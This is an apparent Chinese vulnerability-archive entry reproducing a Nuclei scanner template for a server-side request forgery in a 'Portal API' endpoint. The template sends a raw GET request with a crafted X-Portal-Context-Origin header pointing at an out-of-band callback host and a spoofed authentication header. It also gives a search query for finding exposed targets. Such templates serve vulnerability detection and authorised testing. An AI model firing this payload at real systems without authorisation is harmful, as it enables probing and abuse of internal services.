---
title: 'portal-api-ssrf: Portal API - Server Side Request Forgery'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Portal API
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/portal-api-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/2YnVjCqdr5NM3-K-1HBpVo8c16xzsaVheeF_RzPKs2mRqFZ4GxQPN8Qj80Q3puUsYOoS0QETfIcX99jWIH4uq0-c6AYoFGDJd330WKX2
references:
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.2.8
- https://github.com/projectdiscovery/nuclei-templates
---

# portal-api-ssrf: Portal API - Server Side Request Forgery

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2YnVjCqdr5NM3-K-1HBpVo8c16xzsaVheeF_RzPKs2mRqFZ4GxQPN8Qj80Q3puUsYOoS0QETfIcX99jWIH4uq0-c6AYoFGDJd330WKX2) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Portal API
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A Server-Side Request Forgery (SSRF) vulnerability in the Portal API endpoint by injecting a crafted X-Portal-Context-Origin header.

## PoC

```yaml
id: portal-api-ssrf

info:
  name: Portal API - Server Side Request Forgery
  author: ishowtess
  severity: high
  description: |
    A Server-Side Request Forgery (SSRF) vulnerability in the Portal API endpoint by injecting a crafted X-Portal-Context-Origin header.
  reference:
    - https://owasp.org/www-community/attacks/Server_Side_Request_Forgery
  classification:
    cwe-id: CWE-918
  metadata:
    verified: true
    max-request: 1
    fofa-query: body="/_proxy/api/v3/"
  tags: ssrf,api,portal,http,vuln

http:
  - raw:
      - |
        GET /_proxy/api/v3/portal HTTP/1.1
        Host: {{Hostname}}
        X-Portal-Context-Origin: HttP://{{interactsh-url}}?%00
        X-Portal-Session-Authenticated: true

    matchers:
      - type: dsl
        dsl:
          - 'contains(interactsh_protocol, "http")'
          - 'contains(interactsh_request, "/api/v3/portal")'
        condition: and

    extractors:
      - type: regex
        name: interaction_id
        part: interactsh_request
        regex:
          - "[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}"
# digest: 4a0a0047304502210087773f22d6a4b049111a0cce2bfc706c45642c15c278c3c6334091664db1151c02205a40c27680ad1e4eab52f66b33b1cd03025285470a7fe44248e7700ed96333fd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_portal-api-ssrf-portal-api-server-side-request-forgery.yaml`](../../pocs/2025/2025_portal-api-ssrf-portal-api-server-side-request-forgery.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/portal-api-ssrf.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.2.8
- https://github.com/projectdiscovery/nuclei-templates
